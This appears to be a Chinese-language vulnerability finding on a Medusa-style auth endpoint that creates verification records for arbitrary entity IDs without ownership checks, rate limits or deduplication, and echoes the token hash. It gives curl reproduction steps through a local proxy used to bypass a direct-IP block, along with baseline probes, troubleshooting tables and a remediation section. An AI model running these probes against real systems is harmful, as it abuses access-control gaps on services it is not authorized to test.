# /auth/verification/request 任意实体验证单创建（entity_id 无归属校验 + token_hash 完整回显）

## 一句话
只要持有一枚「有 auth identity、actor_id 为空」的 user JWT，`POST /auth/verification/request` 就一律 201 建验证单，而 `entity_id` / `entity_type` **完全由请求方自填**、服务端不做任何归属校验、不查重、不限频。响应体把 `auth_identity_id`、`token_hash`、验证单 `id` 全部回显。**但只回 token_hash（sha256）不回明文码**，所以造身份链断在「明文码投递」这一环，不是断在鉴权。

## 危害边界（先说清楚，别过度定级）
- 成立：任意持 actorless 身份的调用方，可为**任意** `entity_id` / `entity_type`（含他人 customer 实体、含 admin/user 类型）无限次创建验证单，并在响应里完整读回该验证单记录。
- 成立：该 actorless 身份可 `POST /auth/token/refresh` 无限续签，不会自然过期 ⇒ 上述能力可持续放大。
- **未成立**：明文码只以 `sha256` 存在于 `provider_metadata.token_hash`，`/auth/verification/confirm` 必须提交**明文 code**（实测缺 code → 400）。本轮未观察到任何邮件/通知投递回显 ⇒ **未造出身份、未接管账号、未改密码**。
- 定性：验证子系统被当成「任意实体验证单生成器」的访问控制缺口（对象级归属校验缺失 + 无频控 + 无去重），不是账号接管。

## 前置条件
- 一枚 `actor_id=""`（空串）、`auth_identity_id` 非空的 user JWT。常见来源：注册门关闭/挂验证码之前签发的邮箱身份；或该实现的 `register` 返回体里直接给的那种「已建 identity、未绑定 actor」的 token。
- 该 JWT 的 `auth_identity_id` 在服务端真实存在（否则 401）。
- 通道：本实例**直连 IPv4 恒 403 / 548B**，需走一个可用出口（本例 `curl --http1.1 -x http://127.0.0.1:<port>`）。换目标时先做正控 `GET /health` → 200/2B `OK`，确认信道通再判定。

## 复现

### 0) 基线：先把「哪些是 404、哪些是统一鉴权门」钉死（三态判据，不可混用同一基线）
```bash
API='https://<api-host>'
C="curl -sS --http1.1 -x http://127.0.0.1:<port> -o body -w '%{http_code} %{size_download}\n'"

$C "$API/auth/zz<rand>"                     # Express 404「Cannot GET」≈153B → 该段路由不存在
$C -X POST "$API/auth/zz<rand>"             # Express 404「Cannot POST」≈154B
$C "$API/auth/verification/zz<rand>"        # 401/227B「Unable to retrieve the auth provider with id: zz<rand>」
                                            #   ！两段路径被通用 matcher /auth/:actor/:provider 提前吃掉，不能当 404 基线
$C -X POST "$API/auth/verification/request" -H 'Content-Type: application/json' -d '{}'
                                            # 401/26B ← 统一鉴权门（与 /admin/orders 的 401 逐字节同形）
```
> 关键：`/auth/<段>` 是 Express 原生 404，而 `/auth/<段1>/<段2>` 会被通用 provider matcher 捕获成 401。**判定新端点是否存在，必须按段数选基线**，否则会把「matcher 401」误读成「鉴权门」。

### 1) 主判据：带 actorless JWT 建任意实体验证单
```bash
curl -sS --http1.1 -x http://127.0.0.1:<port> -D - \
  "$API/auth/verification/request" \
  -H "Authorization: Bearer $ACTORLESS_JWT" \
  -H 'Content-Type: application/json' \
  -d '{"entity_id":"zz<rand>e1","entity_type":"customer","code_provider":"token"}'
```
期望 `HTTP 201`，响应体形如：
```json
{"verification":{
  "auth_identity_id":"authid_<...>",
  "entity_id":"zz<rand>e1",              // ← 自填值原样回显，无归属校验
  "entity_type":"customer",
  "code_provider":"token",
  "verified_at":null,
  "requested_at":"<ISO8601>",
  "provider_metadata":{"token_hash":"<sha256 hex>"},
  "metadata":{},
  "id":"authver_<...>"}}
```
判据三件套：**201** + `entity_id` 原样回显（哪怕是随机串/他人实体）+ 响应里同时给出 `auth_identity_id` / `token_hash` / `authver_` id。把 `entity_type` 换成 `admin` / `user` 同样 201 ⇒ 类型维度也无白名单。

### 2) 放大：actorless 身份无限续签
```bash
curl -sS --http1.1 -x http://127.0.0.1:<port> -X POST "$API/auth/token/refresh" \
  -H "Authorization: Bearer $ACTORLESS_JWT" -H 'Content-Type: application/json' -d '{}'
```
期望 `200`，新 token 的 payload 仍为 `actor_id=""`、`auth_provider="emailpass"`、`exp` 顺延 ⇒ 该身份不会自然过期，配合第 1 步可对任意 entity_id 反复建单。

### 3) 证明链条断在明文码（阴性判据，必做，否则会误判成接管）
```bash
curl -sS --http1.1 -x http://127.0.0.1:<port> -X POST "$API/auth/verification/confirm" \
  -H 'Content-Type: application/json' -d '{}'
# 期望 400/77B {"type":"invalid_data","message":"Invalid request: Field 'code' is required"}
```
`confirm` 是**匿名可达**的（`allowUnauthenticated:true` 兑现，已进 handler zod），但必须明文 code，而第 1 步只给 token_hash ⇒ 无解。

### 4) 白盒对照（判断是否同源缺陷）
该实现（medusa 2.21.2 系）的挂载：
- `middlewares`：`/auth/verification/request = authenticate("*",["session","bearer"],{allowUnregistered:true,requireMfa:false})` + `validateAndTransformBody(VerificationRequest{entity_id,entity_type,code_provider 默认 "token",metadata})`；
- `verification/request/route.js`：直接以 `req.auth_context.auth_identity_id` + `req.validatedBody` 调 `requestVerificationWorkflow`，**全链无 entity_id 归属校验、无频率限制、无重复单去重**。

⇒ 与实测逐字吻合。换实例看到同样的 201 + 自填 entity_id 回显，即可按本条定性。

## 复用基线（同族实例可直接比字节族）
| 探针 | 期望 |
|---|---|
| `POST /auth/verification/request`（匿名，body `{}`） | 401 / 26B 统一鉴权门 |
| `POST /auth/verification/request`（actorless JWT） | 201 + `entity_id` 回显 + `token_hash` |
| `POST /auth/verification/confirm`（匿名，body `{}`） | 400 `Field 'code' is required` ⇒ 该端点匿名可达 |
| `POST /auth/token/refresh`（actorless JWT，`{}`） | 200，新 token `actor_id` 仍空 |
| `POST /auth/{customer,user,member}/emailpass/reset-password`（匿名） | 400 「Field 'identifier' is required」 |
| `GET/POST /auth/verification/<rand>` | 401「Unable to retrieve the auth provider with id」← matcher 吃掉，非 404 |
| `GET /auth/<rand>` / `POST /auth/<rand>` | 404「Cannot GET / Cannot POST」 |
> 字节数/md5 随构建与 CDN 变动，**判据用「状态码 + 文案 + 是否原样回显」**，别抄死 size。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| 403 / 548B 恒定 | 直连被前置拦；换出口（本实例需代理信道），先跑 `GET /health` 正控 |
| 401 / 26B | JWT 的 `auth_identity_id` 不存在或已失效；重新取 actorless token |
| 401 / 49B「Invalid token」 | 命中了自定义 `validateToken`（如 `/auth/customer/emailpass/update`），与 26B 统一门不是同一层 |
| 201 但 `entity_id` 被改写/报错 | 该构建做了归属校验（已修）；换其它 entity_type 再试一次确认 |
| 400 参数错误 | body 字段名不同（`entityId` / `entity_type` 之类）；先用空 body 看 zod 报出的字段名 |
| confirm 返回 200 | 说明该实例允许按 `token_hash` 校验或另有明文投递通道 ⇒ 升级为账号接管面，立即停止并重定级 |

## 重开条件（什么时候这条会变成账号接管）
1. 出现任何能读到 verification 明文 token 的通道（notification provider 回显、邮件日志、outbox 首读）；
2. `confirm` 侧出现按 `token_hash` 校验的替代接口；
3. actorless 身份被任何下游路由接受为有效 actor。

## 处置建议
`requestVerificationWorkflow` 在写单前校验 `entity_id` 的归属（entity 是否属于当前 auth_identity / 是否允许该 entity_type），对 `(auth_identity_id, entity_id, entity_type)` 做去重与频率限制，并把 `token_hash` 从响应体里摘掉。